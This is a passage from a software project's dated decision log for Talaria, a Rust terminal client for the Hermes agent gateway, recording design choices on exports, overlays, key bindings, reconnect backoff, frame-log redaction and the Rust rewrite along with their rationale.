**Rationale.** An export leaves Hermes's store and is often shared, and Talaria never records secrets. Hermes's own `/save` exports without redaction unless asked, so this default differs on purpose.

**Rejected alternatives.** Following `/save` (secrets in shared files by default). Asking on every export (an extra key for the common case).

**Revisit when** the operator decides exports should follow `/save`: flip the constant and the tests that assert it.

### The rewind overlay travels in the view, not through a new screen method

**Decision.** `View` carries `rewind: Option<RewindView>` while the overlay is open. The terminal screen (`crates/talaria-cli/src/run.rs`) opens the alternate-screen overlay when that field appears, closes it when it goes, and routes every key to `key_to_rewind` while it is set. The list height reaches the state as `UserAction::RewindViewport` before a key whenever it changed. Issue #233.

**Rationale.** `Screen::input` and `Screen::draw` already receive the view, so the overlay needs no new trait method and no second call site in the loop. The model picker's `sync_models` pattern exists because its view lives outside `AppState`; the rewind view is borrowed straight from it.

**Rejected alternatives.** A `sync_rewind` screen method beside `sync_models` (four more call sites in `app::run`, and the view would have to be copied out of `AppState`). Drawing the overlay from `app.rs` (only the terminal module writes escape sequences).

**Revisit when** a third full-screen overlay arrives; then one overlay slot in the view should replace the per-overlay fields and flags.
### The context is read, the compaction is Hermes's, and the figure waits for a fresh reading

**Decision.** Three local commands read the gateway: `/context` asks what fills
the model's window, `/usage` asks for the session's tokens, calls and cost, and
`/compact` asks Hermes to summarize the earlier conversation. The gateway does
the summarizing; Talaria sends the request with the focus text as it was
typed, waits, and prints what came back. The context figure is hidden from the
status line and from both blocks as soon as a compaction is known — this
client's, another client's, or the gateway's own automatic one — and comes
back with the next usage reading. A block that becomes ready while a turn runs
waits for the turn to end, so the scrollback keeps its order.

**Rationale.** Finished output belongs in the terminal's own scrollback, and a
block that arrives in the middle of a turn would land in the wrong place. The
figure after a compaction describes a conversation that no longer exists, and
showing it would send a person looking for a problem that is not there. The
cost is only shown when the gateway reports one: an estimate that Talaria
invents is worse than an honest gap.

**Rejected alternatives.** Estimating the cost locally (a wrong number with
the authority of a real one); showing the figure until the next reading (it
is several times too high); compacting the scrollback after a compaction (the
earlier messages are the record of what happened); polling the gateway for a
figure (a timer, and frames while the screen is idle).

**Revisit when** the fleet view needs a context figure per session, or a
background session's compaction becomes visible.

### The transcript pager reads the session in memory and calls no gateway method

**Decision.** The full-screen transcript is drawn from the cells the session already holds: the
snapshot the session was opened with, plus every event since. Opening it, searching it, jumping
between the developer's prompts and closing it send nothing to Hermes. The only thing the gateway
told us about older history is the flag on the first row of the resume reply, which the
application keeps as one boolean and shows as a banner.

**Rationale.** The snapshot is already taken when the session opens, so the transcript has
everything it can safely show without another round trip. A second resume is not a read: it
re-runs the gateway's policy refresh, re-asks a deferred model pick and can leave an orphan
runtime behind, and the history verb returns only the live rows with no size budget, so a long
lineage can exceed the eight-mebibyte frame limit and close the whole connection. A transcript
that cannot fail on the network is worth more than one that asks.

**Rejected alternatives.** A second resume when the pager opens (it has side effects, and it
returns the same bounded history). The history verb (it drops the archived rows and has no
budget). The dashboard's bounded history route (a REST surface the architecture reserves for
calls with no RPC). Keeping a client-side copy of every event for the life of the process (it
duplicates the store).

**Revisit when** the gateway offers a bounded, read-only history verb on the socket, so the
archived rows the resume reply leaves out can be fetched in pages.

## 2026-10-24

### Slash palette keys, one-command fallback, and the synthetic frame log (issue #223)

**Decision.** Issue #223 adds four keymap actions, `completion_next`, `completion_prev`, `completion_accept`, and `completion_close`, in the completion context. The action count is the previous twenty plus these four. `command.dispatch` runs only after `slash.exec` returns method-not-found, once for that command, with no latch across commands. The palette is a live-region section under the composer. The stand-in frame log uses scenario `slash-palette`, the file stem, and sets `synthetic` to true.

**Rationale.** Replay already requires the scenario to equal the file name, so a different stand-in scenario name cannot be replayed. The extra field keeps the file visibly synthetic until the operator's recording replaces it. The four keys are shared with mention completion, which lands later. A latched fallback would skip `slash.exec` for every later command after one old gateway.

**Rejected alternatives.** A scenario name other than the file stem (replay rejects it). Hiding commands the gateway refuses in the bare form (the palette shows them, dimmed). Falling back to `command.dispatch` for every later command after the first method-not-found.

**Revisit when** the operator's recording replaces `fixtures/frames/slash-palette.jsonl` and the header no longer contains `synthetic`.

### A slash directive's prompt has one submit path in the application (issue #223)

**Decision.** `CommandRunner::dispatch` runs `slash.exec`, its one `command.dispatch` fallback and one alias, and never submits a prompt. The application loop uses it and turns a `send` or `skill` directive into `Event::SubmitCommand`, so the session reducer emits the single `prompt.submit` through the ordered prompt worker. `CommandService::execute` is the entry point for callers without that pipeline (the mock and live tests): it dispatches and then submits the directive's prompt itself.

**Rationale.** The tests drive `CommandService::execute` alone and expect `prompt.submit` on the wire. The loop must keep prompt order, the held-prompt queue and the existing failure notices, which only the reducer path gives. Calling `execute` from the loop would send the prompt twice.

**Rejected alternatives.** The loop calls `execute` and drops the reducer's `SendPrompt` (prompts could overtake each other, and a refused prompt would lose its notice). `execute` never submits (the mock tests expect the submit).

**Revisit when** the tests drive the application loop instead of the service.

### The palette's local filter ranks by match, then local commands, then name (issue #223)

**Decision.** For `/query` the local filter sorts by exact name, then prefix, then substring; within one of those, local commands come first, then names in alphabetical order. The `complete.slash` reply still replaces the Hermes rows in Hermes's order.

**Rationale.** The decision-table test needs `/pla` to choose `/plan` over `/plan-fast` and, for `/ers`, one Down to land on `/version` after `/personality`; both hold with name order and neither holds with the catalogue's browse order, which the unit specification named.

**Rejected alternatives.** Browse order within a match class (fails both cases). Shorter names first (fails the `/ers` case).

**Revisit when** the unit specification and the tests are reconciled on this order.

**Amended 2026-12-15 (issue #857).** Inside one match class the command this workspace
has run more often now comes first; local commands before Hermes's, then name order,
break a tie as before. With no saved use every count is zero, so the order above,
including the `/pla` and `/ers` cases, is unchanged. The same rule holds once the
`complete.slash` reply arrives: Talaria's matches and the reply's rows are ranked as one
list by match class, then by use. Where use does not decide, Talaria's rows come before
the reply's, and the reply's keep the order Hermes gave them. Before this amendment every
Talaria match, substring ones included, stood above every row of the reply, so a reply
could put a prefix match under a substring match. See "The slash list is ordered by use"
under 2026-12-15.
### Draft editing, history search and shell suspension have explicit keys

**Decision.** Ctrl+G opens the external editor, with Alt+G as its fallback;
Ctrl+R opens history search; Ctrl+Z suspends the interactive client. Edited and
recalled text returns to the composer unsent. The bindings remain configurable.

**Evidence.** `crates/talaria-tui/src/keys.rs` defines the three actions and
defaults. `comfort_keys`, `history_search` and `comforts_pty` exercise routing,
unsent loading, editor return and suspension.

**Mechanism.** The terminal owner routes suspension before other input, gives
active overlays and cards their existing priority, and flushes pending composer
typing before handing a draft to the editor or search. Input pauses while a child
owns the terminal; reacquisition restores modes and probes before reading again.

### Submitted history and attention preferences belong to the client

**Decision.** Keep a separate versioned `.talaria/history.jsonl` in the user's
home rather than sharing another client's history. `[history]` controls saving;
`[notifications]` selects bell and desktop alert kinds and the minimum completion
duration; `[herdr]` controls pane reporting.

**Evidence.** `crates/talaria-app/src/comforts/prompt_history.rs` implements the
store, and `crates/talaria-app/src/config.rs` parses the tables documented in
`docs/configuration.md`. The `prompt_history`, `config_comforts`, `config_doc`
and `attention` tests cover persistence, permissions, opt-out and alert policy.

**Mechanism.** Startup reads only a bounded tail of private JSON-lines history;
accepted submissions append independently of the transcript. Leading-space and
oversized entries remain in memory. Compaction runs after the first frame.
Configuration feeds a pure attention tracker, which decides whether an event
needs an alert independently of terminal output and pane reporting.

### Herdr integration uses its command-line reporting interface

**Decision.** Invoke `herdr pane report-agent` and `herdr pane release-agent`
instead of depending on Herdr's private control protocol. Reporting is enabled
only in the advertised Herdr environment and may be disabled in configuration.

**Evidence.** `crates/talaria-app/src/comforts/herdr.rs` constructs the commands;
the `herdr` tests check argument ordering, sequence numbers, coalescing, failure
notices and release. The live comforts check captures idle, working and blocked
reports with session identity and resume arguments.

**Mechanism.** A worker keeps one child in flight and retains the newest pending
state. Reports carry increasing sequence numbers, sanitized messages and a
bounded deadline. Failures return once through the application event channel;
exit releases reporting authority within a separate bounded wait.
### Image labels stay in the text

**Decision.** Image labels stay in the text. A draft such as `compare [Image #1] with [Image #2]` is sent with those labels in place. The attachments carry the image paths beside the text.

**Rationale.** The labels tell the model which sentence refers to which image. Issue 224.

**Rejected alternatives.** Strip the labels before send.

**Revisit when** the gateway rejects the label text.
### The task checklist is written to the scrollback when the turn ends, and shown again only when it changes

**Decision.** The agent's task checklist is a panel above the composer while the turn runs, one
row per step, with the counts in its header. Ctrl+T collapses it to one row that still names the
step in progress. When the turn ends, the final list is written once into the terminal's own
scrollback as a block, and the panel disappears. A list that was already written comes back as a
live panel only when the agent writes it again with a higher revision; a process that resumes an
idle session writes the plan it finds once, as a block, and nothing more.

**Rationale.** Finished output belongs in native scrollback, where the terminal's search and copy
work, and the block then stays as the record of where the plan stood. A panel that lingers for a
few seconds after the turn would need a timer, and the budget for an idle screen is zero frames.
A plan that reappears above the composer on every prompt reads as new work and is not.

**Rejected alternatives.** A timed linger before the panel goes (a timer, and a frame budget the
screen does not have); showing the plan optimistically from the arguments a tool call announces
when it starts (those arguments may hold only part of the list, so a row can appear that never
existed); a counter in the status line (it loses the steps, which is the part a person reads).

**Revisit when** the fleet view needs a checklist per session, or a background session's plan
becomes visible.

### Restore, re-read, then rewind only if the chosen prompt is still active

**Decision.** A rewind that also restores files sends `rollback.restore`, reads the session again, and sends `session.mutate` operation `rewind` only when that read still shows the chosen prompt as active. `/diff` with no git path is `rollback.session_diff`, the comparison against the oldest checkpoint Hermes still keeps.

**Rationale.** Hermes removes the newest exchange by its own rule, which can be a different row from the one the person chose. Sending the rewind before the read would target a row the restore may already have removed. The session diff is the comparison `/diff` promises. Git's own diff stays available as `!git diff`.

**Rejected alternatives.** Rewind first and restore second (the restore then removes whatever is newest after that rewind). Treat `/diff` as `git diff` (that hides the checkpoint comparison).

**Revisit when** Hermes stops removing a turn during a whole-folder restore, or the operator chooses git diff as the meaning of `/diff`.
### Paste history restores payloads only through explicit recall

**Decision.** A bounded, process-wide paste archive retains one copy of each paste's
text. Editing or submitting a draft releases its active paste chips. Only an explicit
history recall restores archived paste chips; typing an old label never restores a
payload. Oldest texts are evicted across active drafts and history under the same
16 MiB budget, while one oversized paste can remain as the sole retained text.

Media for a submitted draft is transferred to that submission's identity. A receipt
releases it; a refusal or unknown outcome restores the original display and its owned
payloads. A later draft cannot attach an older image merely by reusing its label.

**Rationale.** Issue #224 requires useful pasted-text history while preserving the
rule that edited or hand-retyped labels do not silently regain attachments.

**Rejected alternatives.** Retaining every label as active, restoring payloads on
every non-typed edit, or discarding archived paste text after admission.

**Revisit when** draft history stores expanded text instead of display labels.

## 2026-10-23

### Prompt-card calls run in spawned tasks behind one async lock

**Decision.** The prompt service of `crates/talaria-app/src/prompts.rs` sits behind a `tokio::sync::Mutex`. Every call to it (a server request, an answer, the deny before an interrupt, a connection change) runs in a spawned task that sends its notices and events back to the loop as a message. Session calls (`prompt.submit`, `session.interrupt`, recovery) run the same way through `SessionService::execute` and `recover`.

**Rationale.** The service's methods take `&mut self` across network awaits, and the loop must never wait on the network, so the keys stay live during an approval answer.

**Rejected alternatives.** Awaiting the service inside the loop (freezes typing for up to 300 seconds during an approval answer); one task per service with its own queue (more code for the same ordering).

**Revisit when** a refused server request must be answered within 100 ms while an approval answer is in flight: today it waits for the lock.

### A gateway that lacks a creation option fails the launch with exit 1

**Decision.** `OptionNotOffered`, `CwdNotOffered` and `NoSessionSource` are `UsageError` values, but they turn into exit code 1, not 2.

**Rationale.** They describe the gateway, not the command line: the same command works against a gateway that offers the option. Exit 2 stays for what the person typed.

**Revisit when** the operator wants every `UsageError` to share one exit code.

### Continue is folder-strict

**Decision.** Continue is folder-strict: it resumes the latest session whose workspace is this folder (the git top level when the folder is in a repository, otherwise the folder itself). It does not fall back to a session from another folder. A session whose folder cannot be read is refused. Naming a session by id still opens it, and shows a notice when it belongs elsewhere.

**Rationale.** The gateway's lookup is wider than the promise "the most recent session of this folder". A fallback would edit the wrong project because the session's folder does not change.

**Rejected alternatives.** Match the gateway's wider lookup (opens the wrong project); try a terminal breadcrumb first (the promise is the folder, not the terminal).

**Revisit when** a person can pass an explicit folder, or sessions can move between folders.

## 2026-10-23

### One Esc interrupts a running turn and keeps the draft

**Decision.** The composer's `interrupt` action (Esc by default) returns `Interrupt` on the first
press while a turn runs and leaves the draft untouched; with no turn it only clears a visible exit
hint. Ctrl+C clears a draft first, then interrupts, then asks for a second press within 2 seconds
before it exits.

**Rationale.** A single press is faster, and keeping the draft makes an accidental interrupt
cheap to recover from. Hermes's own terminal interface needs two presses within 500 ms and only on
an empty draft; Talaria deliberately differs. Ctrl+C asks before exiting because people press it by
habit.

**Rejected alternatives.** Hermes's double Esc. Exiting on the first Ctrl+C of an idle, empty
composer.

**Revisit when.** The operator overturns the single Esc, or accidental interrupts show up in use.

### The status settings live in a table named `[status]`

**Decision.** The loader reads `[status]` (`command`, `interval_seconds`) and `[environment]`
(`allowlist`), the names of the frozen status-line contract in `docs/formats/status-line.md`,
not the roadmap's `[status_line]`. The command stays one raw string; splitting and running it
belong to the status line. That contract also names a repository config file and an interval
environment override, which this loader does not read; those lines become wrong at merge and the
phase decides how they are corrected.

**Rationale.** The frozen document is the contract the status line builds against; the roadmap
wording cites it.

**Rejected alternatives.** `[status_line]`, which would break the frozen contract.

**Revisit when.** The operator rules on the table name, or the status-line contract is revised.

### No default key on F1, F2, Ctrl+B or Ctrl+S

**Decision.** None of the twenty composer defaults uses F1, F2, Ctrl+B or Ctrl+S. A file may still
bind them; the key map keeps the binding and adds a notice that the key may not reach Talaria.
Newline has three defaults (Shift+Enter, Alt+Enter, Ctrl+J), and Backspace also answers to Ctrl+H.

**Rationale.** macOS takes F1 and F2, Herdr takes Ctrl+B when nested, and Ctrl+S is the old flow
control stop key that a layer between the terminal and Talaria may still take. Ctrl+J and
Alt+Enter work without the Kitty keyboard protocol; some terminals send Backspace as Ctrl+H. A
carried 0.6 file binds `interrupt` to Ctrl+S, and refusing it would discard a stated choice.

**Rejected alternatives.** Refusing the four keys in the file. Keeping them silently.

**Revisit when.** The terminal matrix shows one of the four reaching Talaria everywhere, or a
default proves unreachable in a terminal in daily use.

### The configuration document tests fail on the fence count while the loader is a stub

**Decision.** `config_doc` and `keymap_doc` count fenced toml blocks in `docs/configuration.md`
before they call `parse` or `KeyMap::from_entries`. This commit leaves that document as it is.

**Rationale.** The document on this branch has two toml fences. The count runs first, so the red
failure names the document. The loader in this commit is a stub, and a panic there would hide the
stale document.

**Rejected alternatives.** Calling the loader first. Editing the document in the same commit as the
red tests.

**Revisit when.** The document has one toml block and both tests pass.

### talaria-tui depends on talaria-app only for tests and the example

**Decision.** `talaria-tui` lists `talaria-app` as a development dependency. `talaria-app` does not
depend on `talaria-tui`. The example and the keymap document test call the application loader.

**Rationale.** Key names stay strings in the application crate. A development edge is ignored by
the layering test, so the shipped graph still has no path from the application crate to the
terminal crate, and no cycle.

**Rejected alternatives.** A second toml reader in the terminal crate. A normal dependency from
`talaria-tui` to `talaria-app`. A dependency from `talaria-app` to `talaria-tui`.

**Revisit when.** The layering test starts counting development edges, or a later unit's binary is
the only caller of the loader.

### Property tests stay on the workspace proptest pin

**Decision.** The property tests use the workspace pin `proptest = "=1.11.0"`. The unit text names
1.12.0. This commit does not change the pin.

**Rationale.** The workspace already pins 1.11.0, and the tests use that release's configuration
field `failure_persistence: None`.

**Rejected alternatives.** Bumping the workspace pin in this commit. Adding a direct 1.12.0
requirement next to the workspace pin.

**Revisit when.** The workspace moves to proptest 1.12.0 or newer for another reason.

## 2026-10-23 — Scrollback is asserted with `alacritty_terminal`, resize follows a stated model with cursor-relative moves, and there is no hardware caret

**Decision.** The inline renderer's scrollback tests feed the bytes to `alacritty_terminal`
0.26.0 (with `vte` 0.15.0), and `vt100` 0.16.2 serves only screen snapshots. A resize does not
query the terminal; Talaria applies `alacritty_terminal`'s resize model: a shrink drops rows below
the cursor first, then pushes rows from the top into scrollback, and a grow pulls rows back from
scrollback. The cursor stays hidden and parked on column 0 of the viewport's last row after
every operation, and moves after start-up are written relative to the parked cursor rather than
with absolute row numbers or a top-anchored scroll region (except at start-up, after a resize
notification, and on overlay close, which re-anchor absolutely). A commit moves relative to the
viewport top, clears below with `ESC [ J`, writes committed lines with `CRLF` so the screen
scrolls naturally into native scrollback, and repaints the live region from the last frame.
The composer draws its caret as a styled cell.

**Rationale.** `vt100` records no scrollback while a scroll region is set, which makes the most
important assertion vacuous. A cursor query after start-up races the key reader for the reply.
Because `tmux` 3.7c resizes the pane grid immediately but rate-limits `SIGWINCH` delivery to at
most one signal per 250 ms, absolute row coordinates (`DECSTBM` scroll regions and absolute
`CSI row;col H` moves) written during that 250 ms window land on stale row indices and corrupt
history; relative moves stay anchored to the content line `tmux` keeps the cursor on.

**Rejected alternatives.** `vt100` for every test; a cursor query on each resize, as OpenAI
Codex does; `DECSTBM` scroll regions with absolute row coordinates during streaming commits
(fails `tmux_scrollback` whenever commits arrive within 250 ms of a resize); showing the hardware
cursor for input method editors (it moves the cursor the model depends on).

**Revisit when** a terminal in the manual matrix breaks the model, or when input method editor
support needs a visible caret.

## 2026-10-23 — Half-jitter backoff, 1 to 30 s

**Decision.** Reconnect delays use half-jitter. Attempt 1 waits the 1 s floor. Later
attempts draw inside the upper half of a ceiling that doubles until 30 s
(`Backoff::delay` in `crates/hermes-client/src/liveness.rs`).

**Rationale.** Hermes draws full jitter that can be zero and then hot-loops a dead
gateway. Rejected alternative: Hermes's full jitter from 0.

**Revisit when.** A floor of 1 s proves too slow on a local gateway.

## 2026-10-23 — Grace tick after a late heartbeat tick

**Decision.** A heartbeat tick more than two intervals late only sends a ping. It does
not declare the link dead (`HeartbeatClock::on_tick`).

**Rationale.** Hermes treats that late tick, with a ping still outstanding, as death.
Machine sleep would then look like a dropped socket. Rejected alternative: immediate
death on a late tick.

**Revisit when.** Sleep detection becomes available from the platform.

## 2026-10-23 — Replay failure becomes a gap

**Decision.** A failed, timed-out, or mismatched `session.resume` or
`session.events.since` becomes one gap. `ReplayTracker::on_replay_failed` records that
replay failure. A not-found reply forgets the session instead.

**Rationale.** Hermes swallows replay errors, so the client can look attached while the
transcript has a hole. Rejected alternative: swallowing those errors.

**Revisit when.** Talaria gains a history backstop that can fill a failed window without
a snapshot.

## 2026-10-23 — No retry of the first connection

**Decision.** `Link::start` dials once. A failed first connection is returned to the
caller and is not retried.

**Rationale.** Someone starting Talaria with no gateway should see the reason and the
next step at once, not a reconnect loop. Rejected alternative: retrying from start-up.

**Revisit when.** Talaria gains a background mode that should wait for a gateway.
## 2026-10-23 — The frame log moves to version 3 and answers to server requests are withheld by default

**Decision.** The recorder writes frame log version 3 (`docs/formats/frame-log.md`): a header with
`endpoint` and `subprotocols`, and records with a monotonic `tMs` and a connection `generation`
instead of a wall-clock `at` and a `profile`. `ReplaySource` reads version 3 only. Redaction runs
on a writer thread behind a bounded queue before anything is written. The answer to every server
request is withheld whole except an `approval` answer, which keeps only `choice` and `all`.

**Rationale.** The Rust client has one connection per process with a generation counter, so the
version 2 multi-profile shape describes nothing it does. A bounded queue keeps recording off the
path that serves the screen and states what it dropped, where an unbounded queue grows without
limit on a stalled disk and a blocking one stalls the session. Withholding by default means a
server request added by a later Hermes cannot leak its answer; a deny-list would have to be right
about all sixteen requests of v0.22.4, four of which return screen or page content.

**Rejected alternatives.** Keep reading versions 1 and 2 (their corpora were recorded against an
older protocol and nothing needs them); a list of answers to withhold (fails open on a new
request); redacting on the caller's thread (simpler, but the cost lands on the hot path); a hash
chain (it cannot be redacted after the fact, so it waits for a later decision).

**Revisit when** a reducer test needs the answer of a server request other than `approval`, or
phase 3 records several gateways into one file.
## 2026-10-23

### The session reducer takes the raw event params with the decoded frame

**Decision.** `Event::Session` is `{ session_id, frame, raw }`. `frame` is the decoded
`EventFrame`. `raw` is the whole `params` object. The reducer reads the envelope (`seq`,
`replay_epoch`, `execution_generation`, `authority_epoch`, `admission_id`) from `frame`, and every
payload field from `raw["payload"]`. Effects are values returned by `update`. The reducer does not
call the transport.

**Rationale.** Parent issue 192, contradiction C-2, and P1-05 section 5.1. The architecture sketch
`Event::Session(SessionId, Notification)` drops `seq`, the replay epoch, and fields the generated
contract leaves out (`is_error`, `context`, and usage counters that must stay absent rather than
zero). A pure function that returns effects can be compared with recorded outbound frames.

**Rejected alternatives.** (a) The sketch's `(SessionId, Notification)` shape. (b) Calling the
gateway from `update`. (c) Merging usage from the generated struct, whose counters default to zero
and cannot tell a missing field from a zero reading.

**Revisit when.** The contract declares `seq`, the replay epoch, and the payload fields this unit
reads from raw JSON, or more than one session is driven at once (P3-01).

### The resume snapshot in the P1-05 tests is built from the contract, not from a recording

> Since 2026-12-29 there is a recording as well, `fixtures/frames/edit-and-resume.jsonl`. The file described here stays for its approval
> prompt, which the recording doesn't have.

**Decision.** `crates/talaria-core/tests/data/resume_snapshot.jsonl` is a version 3 frame log whose
`session.resume` result is a `CanonicalSnapshot` filled by hand. The rows are the wire example in
P1-05 section 4: the user text "What files are in this directory? Answer in one sentence.", a tool
row `terminal` / `call-2` / `ls -la`, and the assistant sentence from that example. `last_sequence`
is 8 and `replay_epoch` is `id-0002`, both placeholders. `display_messages` repeats those rows. One
approval prompt is present so the file meets the section 12.1 content check. It is not a recording
of `tool-diff.jsonl`, because that file is not in `fixtures/frames/` (issue 201 is open). The seven
golden files under `tests/golden/` are the same kind of stand-in: the `describe` shape from section
12.3, written for the roles issue 201 will record. Replay tests name a missing role and stop before
they compare a golden.

**Rationale.** Parent issue 192, contradiction C-4. P1-04 records seven scenarios and no
`session.resume`. This unit does not write under `fixtures/frames/` and does not edit
`tools/record-fixture/`.

**Rejected alternatives.** (a) Inventing a `tool-diff.jsonl` recording in `fixtures/frames/`.
(b) Skipping the resume test until issue 201 merges. (c) Generating the goldens by running the
reducer.

**Revisit when.** Issue 201 lands `fixtures/frames/tool-diff.jsonl`. Rebuild `resume_snapshot.jsonl`
from that fixture's submit text, streamed segments, tool id, last `seq`, and epoch. Rewrite each
golden from its recording. If a recorded `session.resume` with `display_messages` is added, test 10
uses that recording and this hand-built file stays for the other snapshot tests.

## 2026-10-23 — Generate Hermes protocol bindings offline with narrow schema corrections

**Decision.** Use a Python 3.9 standard-library generator with cargo-typify 0.8.0
in its default builder mode. Vendor the pinned Hermes contract and license
byte-for-byte. Commit the sorted owner-method list extracted from the pinned
Hermes handler functions so normal regeneration requires no source checkout or
network. Drift refreshes that list when supplied a matching checkout, and reports
binding failures separately from historical recording outcomes.

The architecture review's approved-with-amendments ruling for issue 196,
specification section 4.1, permits discriminator-only const-to-enum conversion
with local title removal and six named inline string enum title removals across
Status, Scope, and Kind. These include CanonicalPendingPrompt.kind, keeping
the v0.22.5 drift check free of its new Kind title collision.
The generator retains unrelated constants and defaults, and validates remaining
enum titles before writing output. Protocol corrections, including prompt.submit's
required admission identifier and refusal of unattended approval, remain in
`overrides.rs`.

**Rationale.** These rules preserve wire discriminators without handwritten
protocol types, custom typify templates, or blanket removal of schema keywords.
The committed input makes offline checks reproducible. The settled coverage
command uses `--ignore-filename-regex /generated/`; the workflow, repository
profile and baseline expectation remain owned by issue 195. Workspace line
coverage is 92.60% across 311 lines with that exclusion; inline test code counts.

**Revisit when.** Hermes adds a discriminator, a received constrained string,
or a conflicting inline enum title; or typify gains reliable const and title
handling. Such changes require a named rule and independent regression evidence.

## 2026-10-23

### The patterns guide is compiled, its bans are mechanical, and the viewport is fixed

**Decision.** The patterns guide, `docs/agents/patterns.md`, is the conventions document every Rust
unit reads after its issue. Three conventions come with it. (1) The guide is compiled: the
`tools/patterns-check` crate includes it as crate documentation, so `cargo test --workspace` runs
each of its six examples as a doctest, and structural tests fix its headings, fence tags, rules
table, pinned versions and line limit (399). (2) Interfaces the bake-off proved harmful are banned
mechanically: `clippy.toml` bans ten ratatui methods and `ratatui::DefaultTerminal`, a canary test
in the `rust-check` job proves each ban resolves, and text scans in
`tools/patterns-check/tests/boundaries.rs` cover what clippy cannot ban (`Viewport::Inline`,
terminal-mode calls outside `crates/talaria-tui/src/terminal.rs`, switched-off lints and the quoted
`"unattended"` key). (3) Nothing uses `Viewport::Inline`; the terminal module moves a fixed
viewport itself, which is stricter than ADR-0010's ban on inline-viewport resizing after start-up.

**Rationale.** In the stack bake-off
([u16, section 3](../handoff/2026-10-22-next-steps/research/u16-stack-bakeoff.md#3-fixes-grouped-by-cause)),
6 of the Rust Sonnet builder's 11 fixes were terminal-library or language fixes, and four came from
interfaces this guide now bans. A guide whose examples are not compiled rots silently, and every
later unit copies it. Clippy only warns about a misspelled `clippy.toml` path, and `-D warnings`
does not make that fatal, so the ban list needs its own exact-list test and a canary. The inline
viewport queries the cursor on every resize, which races the key reader.

**Rejected alternatives.** (a) Prose-only conventions in `AGENTS.md`: unchecked, and too long for
that file. (b) Examples tagged `no_run` or `ignore`: they compile nothing that matters. (c) Banning
`Viewport::Inline` through clippy: enum variants cannot be listed in `clippy.toml`. (d) A second
dependency-edge checker: the layering tests in `crates/talaria-core/tests/layering.rs` already own
that. (e) A snapshot crate for render tests: literal row lists keep the expected screen readable in
the test source.

**Revisit when.** A ratatui upgrade moves a banned path (the canary fails on "does not refer to a
reachable"), the terminal module needs a second file on the allow-list, or the guide cannot hold a
new convention under 400 lines.

### Talaria is rewritten in Rust against the Hermes gateway (ADRs 0007 to 0012 accepted)

**Decision.** The operator accepted the six draft ADRs of the 2026-10-22 handoff as drafted, with
no amendments, and answered the eight open questions in issue #194 (`P0-01`) as follows:
- Decision 1: rewrite Talaria in Rust with ratatui, crossterm and tokio, accepting
  [ADR-0007](../../platform-specs/04-architecture/adrs/0007-attach-to-the-hermes-session-authority.md),
  [ADR-0008](../../platform-specs/04-architecture/adrs/0008-protocol-types-are-generated-from-the-hermes-contract.md),
  [ADR-0009](../../platform-specs/04-architecture/adrs/0009-finished-output-lives-in-native-scrollback.md),
  [ADR-0010](../../platform-specs/04-architecture/adrs/0010-rust-and-ratatui.md),
  [ADR-0011](../../platform-specs/04-architecture/adrs/0011-workflows-run-in-a-detachable-runner.md)
  and [ADR-0012](../../platform-specs/04-architecture/adrs/0012-verification-is-proportionate.md).
- Decision 2: the rewrite stays in this repository; `main` is tagged `python-final` and reset there.
- Decision 3: the command stays `talaria`, shipped through GitHub releases and a Homebrew tap, with
  no package registry publishing.
- Decision 4: no non-Hermes agents in the fleet view for now; internal events use the Agent Client
  Protocol's vocabulary so the adapter stays cheap to add later.
- Decision 5: no; the local gateway is the daily path and remote gateways stay in phase 6.
- Decision 6: no upstream contributions to Hermes; #281 (`P6-08`) closes and the client-side
  workarounds (hand-typed canonical events and overrides) stay.
- Decision 7: the interim daily driver is `hermes --tui --native`, with no further changes to the
  Python client.
- Decision 8: "an always-running agent" means reading (a), the backend keeps agents alive with no
  client attached; #247 (`P3-09`) is not built.

The record is the operator's
[`decisions recorded` comment](https://github.com/infiquetra/talaria/issues/194#issuecomment-6374197257).

**Rationale.** The Python client takes 1.2 s from launch to a usable composer against a live backend
and shows keystrokes 107 ms late at the 95th percentile while a reply streams
([02-current-state.md](../handoff/2026-10-22-next-steps/02-current-state.md#what-was-measured), the
handoff's 2026-10-22 measurements, not re-measured here). Its approval path cannot answer prompts on
current Hermes ([handoff README](../handoff/2026-10-22-next-steps/README.md)). Hermes now publishes a
generated contract, so protocol types can be generated from it instead of transcribed by hand
([ADR-0008](../../platform-specs/04-architecture/adrs/0008-protocol-types-are-generated-from-the-hermes-contract.md)).

**Rejected alternatives.** (a) TypeScript with OpenTUI on Bun: easier for moderate agents to build,
but far heavier at runtime and slower to attach; it stays the named fallback in ADR-0010.
(b) Keeping and patching the Python client: its approval path is broken against current Hermes.
(c) A new repository for the rewrite (decision 2). (d) Renaming the product before the rewrite
(decision 3). (e) Building the Agent Client Protocol adapter in the first fleet release (decision 4).
(f) A remote Hermes gateway as a daily path, moving remote sign-in into phase 3 (decision 5).
(g) Proposing upstream contributions to Hermes and keeping #281 (`P6-08`) (decision 6). (h) Keeping
and patching the Python client as the daily driver (decision 7). (i) Reading (b), a named resident
agent that is always available to message (decision 8).

**Revisit when.** From
[ADR-0010](../../platform-specs/04-architecture/adrs/0010-rust-and-ratatui.md#revisit-when):
- Either switching condition of ADR-0010 decision 4 occurs: the inline renderer (#203 (`P1-06`))
  fails its acceptance twice at the top building tier (Opus 5.5 high), or more than two other
  phase 1 units need a terminal library workaround.
- Hermes publishes its TypeScript client as a supported, versioned package and OpenTUI reaches 1.0;
  reconsider at the start of phase 2.
- A real terminal benchmark shows that the start-up and memory differences cannot be perceived in
  daily use ([stack bake-off](../handoff/2026-10-22-next-steps/research/u16-stack-bakeoff.md)).

## 2026-10-22

### The v0.7.0 work is issued as GitHub issues with committed unit specifications

**Decision.** The 2026-10-22 handoff's roadmap becomes a set of GitHub issues under the Objective
`Talaria v0.7.0` on the Operations board: one capability issue per phase slice, with the building,
acceptance, decision and exploration units as its sub-issues. Each building and acceptance issue is
the contract, kept under 40,000 characters: requirements restated inline, the tests to write before
any code, user acceptance scenarios in a fixed `UAT-n` shape (persona, covers, runner, given, when,
then, evidence), acceptance criteria that each name a runnable check, and stop conditions. The depth
lives in a unit specification under `docs/handoff/2026-10-22-next-steps/units/`, linked as the
issue's first reference: each Hermes fact with its file and line at v0.22.4, request and result
shapes, edge cases and test notes. When an issue and its specification disagree, the issue wins and
the disagreement is reported on the issue. Each capability issue makes its planner re-check the
Hermes facts before any child starts, and the first issue (P0-01) records the operator's decisions
on the draft ADRs; every later unit depends on it through the dependency chain.

**Rationale.** The issues are meant to be built test-first by models below the drafting tier. The
specifications run from about 16,000 to 128,000 characters, past GitHub's 65,536-character body
limit, and a body that long stops working as a checklist. Committed beside the code, the evidence
is versioned with what it describes. Every draft went through two review rounds: a fact-check
against the Hermes source and a simulated builder (a smaller model asked what it would have to ask
